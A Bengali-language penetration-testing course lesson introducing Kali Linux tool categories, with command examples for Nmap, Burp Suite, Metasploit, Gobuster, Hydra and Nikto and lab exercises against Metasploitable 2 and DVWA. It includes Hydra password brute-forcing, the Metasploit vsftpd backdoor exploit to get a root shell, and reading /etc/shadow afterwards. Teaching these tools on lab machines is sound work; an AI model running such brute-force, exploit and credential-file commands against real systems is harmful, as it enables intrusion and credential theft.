# ক্লাস ১০: Kali Linux ও সিকিউরিটি টুলস পরিচিতি 🐉

## 📌 এই ক্লাসে যা শিখবেন

- Kali Linux কী ও কেন ব্যবহার হয়
- ক্যাটাগরি অনুযায়ী টুলস পরিচিতি
- Nmap, Burp Suite, Metasploit, Wireshark বেসিকস
- টুল ইনস্টল ও আপডেট
- কাস্টমাইজেশন

---

## ১. Kali Linux কী?

Kali Linux হলো **Debian-based** Linux ডিস্ট্রিবিউশন যা বিশেষভাবে **Penetration Testing ও Security Auditing** এর জন্য ডিজাইন করা হয়েছে। এতে **600+** প্রি-ইনস্টলড হ্যাকিং টুল আছে।

---

## ২. টুল ক্যাটাগরি

### 🔍 Information Gathering

| টুল              | কাজ                               |
| ---------------- | --------------------------------- |
| **Nmap**         | পোর্ট স্ক্যানিং ও সার্ভিস ডিটেকশন |
| **Maltego**      | OSINT ও ভিজ্যুয়াল রিকনেসান্স     |
| **theHarvester** | ইমেইল, সাবডোমেইন, IP সংগ্রহ       |
| **Recon-ng**     | ওয়েব রিকনেসান্স ফ্রেমওয়ার্ক     |
| **Amass**        | সাবডোমেইন এনিউমারেশন              |
| **Shodan**       | ইন্টারনেট-সংযুক্ত ডিভাইস সার্চ    |

### 🕸️ Web Application Analysis

| টুল            | কাজ                                            |
| -------------- | ---------------------------------------------- |
| **Burp Suite** | ওয়েব অ্যাপ টেস্টিং (⭐ সবচেয়ে গুরুত্বপূর্ণ!) |
| **OWASP ZAP**  | ফ্রি ওয়েব স্ক্যানার                           |
| **Nikto**      | ওয়েব সার্ভার স্ক্যানার                        |
| **Gobuster**   | ডিরেক্টরি/ফাইল ব্রুট ফোর্স                     |
| **SQLMap**     | SQL Injection অটোমেশন                          |
| **WPScan**     | WordPress স্ক্যানার                            |

### 💣 Exploitation Tools

| টুল              | কাজ                          |
| ---------------- | ---------------------------- |
| **Metasploit**   | এক্সপ্লয়ট ফ্রেমওয়ার্ক (⭐) |
| **SearchSploit** | এক্সপ্লয়ট ডেটাবেস সার্চ     |
| **BeEF**         | ব্রাউজার এক্সপ্লয়টেশন       |

### 🔑 Password Attacks

| টুল                 | কাজ                              |
| ------------------- | -------------------------------- |
| **John the Ripper** | পাসওয়ার্ড ক্র্যাকার             |
| **Hashcat**         | GPU-based হ্যাশ ক্র্যাকার        |
| **Hydra**           | অনলাইন ব্রুট ফোর্স               |
| **CeWL**            | ওয়েবসাইট থেকে ওয়ার্ডলিস্ট তৈরি |

### 📡 Wireless Attacks

| টুল             | কাজ                            |
| --------------- | ------------------------------ |
| **Aircrack-ng** | WiFi ক্র্যাকিং সুইট            |
| **Wifite**      | অটোমেটেড WiFi হ্যাকিং          |
| **Kismet**      | ওয়্যারলেস নেটওয়ার্ক ডিটেক্টর |

### 🔬 Sniffing & Spoofing

| টুল           | কাজ                             |
| ------------- | ------------------------------- |
| **Wireshark** | নেটওয়ার্ক প্যাকেট অ্যানালাইজার |
| **tcpdump**   | CLI প্যাকেট ক্যাপচার            |
| **Ettercap**  | MITM আক্রমণ                     |
| **Responder** | LLMNR/NBT-NS পয়জনিং            |

---

## ৩. Nmap — পোর্ট স্ক্যানার (⭐ সবচেয়ে গুরুত্বপূর্ণ টুল!)

```bash
# বেসিক স্ক্যান
nmap 192.168.56.102

# সার্ভিস ভার্সন ডিটেকশন
nmap -sV 192.168.56.102

# OS ডিটেকশন
nmap -O 192.168.56.102

# Aggressive scan (sV + O + scripts + traceroute)
nmap -A 192.168.56.102

# সব পোর্ট স্ক্যান
nmap -p- 192.168.56.102

# নির্দিষ্ট পোর্ট
nmap -p 21,22,80,443 192.168.56.102

# UDP স্ক্যান
nmap -sU 192.168.56.102

# NSE Scripts
nmap --script vuln 192.168.56.102
nmap --script=http-enum 192.168.56.102

# Stealth scan
nmap -sS -T2 192.168.56.102

# আউটপুট সেভ
nmap -oN scan.txt 192.168.56.102
nmap -oX scan.xml 192.168.56.102
nmap -oA scan_all 192.168.56.102
```

---

## ৪. Burp Suite বেসিকস

```
Burp Suite হলো ওয়েব অ্যাপ টেস্টিং এর সবচেয়ে জনপ্রিয় টুল।

কম্পোনেন্ট:
├── Proxy     → HTTP ট্রাফিক ইন্টারসেপ্ট ও মডিফাই
├── Repeater  → রিকোয়েস্ট বারবার পাঠান ও পরিবর্তন করুন
├── Intruder  → অটোমেটেড অ্যাটাক (brute force, fuzzing)
├── Scanner   → অটোমেটিক vulnerability scanner (Pro)
├── Decoder   → Encode/Decode (Base64, URL, HTML)
├── Comparer  → রেসপন্স তুলনা
└── Extender  → প্লাগইন/এক্সটেনশন

সেটআপ:
১. Burp Suite চালু করুন
২. Proxy → Options → Listener: 127.0.0.1:8080
৩. Browser এ Proxy সেট করুন: 127.0.0.1:8080
৪. Burp CA Certificate ইনস্টল করুন (HTTPS এর জন্য)
```

---

## ৫. Metasploit বেসিকস

```bash
# Metasploit চালু
msfconsole

# মডিউল সার্চ
search vsftpd
search type:exploit platform:linux

# মডিউল ব্যবহার
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 192.168.56.102
exploit

# সাধারণ কমান্ড
show exploits         # সব exploit দেখুন
show payloads         # সব payload দেখুন
show auxiliary        # সব auxiliary দেখুন
info                  # মডিউল তথ্য
back                  # আগের মেনুতে ফিরুন
```

---

## ৬. অন্যান্য প্রয়োজনীয় টুল

### Gobuster — ডিরেক্টরি ব্রুট ফোর্স

```bash
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt
gobuster dns -d target.com -w /usr/share/wordlists/subdomains.txt
```

### Hydra — অনলাইন ব্রুট ফোর্স

```bash
# SSH ব্রুট ফোর্স
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102

# FTP
hydra -l admin -P wordlist.txt ftp://192.168.56.102

# HTTP POST
hydra -l admin -P wordlist.txt 192.168.56.102 http-post-form \
"/login:user=^USER^&pass=^PASS^:Login failed"
```

### Nikto — ওয়েব সার্ভার স্ক্যানার

```bash
nikto -h http://192.168.56.102
```

---

## ৭. ল্যাব অনুশীলন

### ল্যাব ১: Metasploitable 2 স্ক্যান ও এক্সপ্লয়ট

```bash
# Step 1: Nmap স্ক্যান
nmap -sV -sC 192.168.56.102

# Step 2: vsftpd exploit
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
exploit
# Root shell পাওয়া গেছে!

# Step 3: তথ্য সংগ্রহ
whoami
cat /etc/shadow
ifconfig
```

### ল্যাব ২: DVWA তে ওয়েব স্ক্যান

```bash
# Nikto স্ক্যান
nikto -h http://localhost

# Gobuster
gobuster dir -u http://localhost -w /usr/share/wordlists/dirb/common.txt
```

---

## ৮. টুল আপডেট ও ম্যানেজমেন্ট

```bash
# Kali আপডেট
sudo apt update && sudo apt upgrade -y

# নতুন টুল ইনস্টল
sudo apt install tool-name

# Searchsploit আপডেট
searchsploit -u

# Metasploit আপডেট
sudo msfupdate

# Python টুল (pip)
pip3 install tool-name
```

---

## ✅ চেকলিস্ট

- [ ] Kali Linux এর টুল ক্যাটাগরি জানি
- [ ] Nmap দিয়ে স্ক্যান করতে পারি
- [ ] Burp Suite সেটআপ করেছি
- [ ] Metasploit বেসিকস বুঝি
- [ ] Gobuster, Hydra, Nikto ব্যবহার করতে পারি
- [ ] Metasploitable 2 এ প্রথম exploit চালিয়েছি

---

**🎉 ফাউন্ডেশন ফেজ সম্পন্ন! এখন আপনি নেটওয়ার্কিং ও ইনফ্রাস্ট্রাকচার সিকিউরিটিতে যাওয়ার জন্য প্রস্তুত!**

---

[⬅️ আগের ক্লাস](class-9.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ১১ — অ্যাডভান্সড নেটওয়ার্কিং](class-11.md)
